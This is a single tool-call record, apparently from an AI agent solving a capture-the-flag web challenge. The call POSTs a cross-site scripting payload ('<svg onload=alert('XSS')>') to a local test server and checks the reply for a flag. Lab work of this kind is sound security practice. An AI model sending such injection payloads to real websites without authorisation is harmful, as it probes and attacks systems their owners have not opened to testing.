# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if POST form submission triggers different server-side processing that returns flag","directly_call_identifier":"post_form_xss_flag_check","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","keyword":"flag","method":"POST","post-params":"name=\u003csvg onload=alert('XSS')\u003e","timeout":10,"url":"http://127.0.0.1:32806/page"}}
```

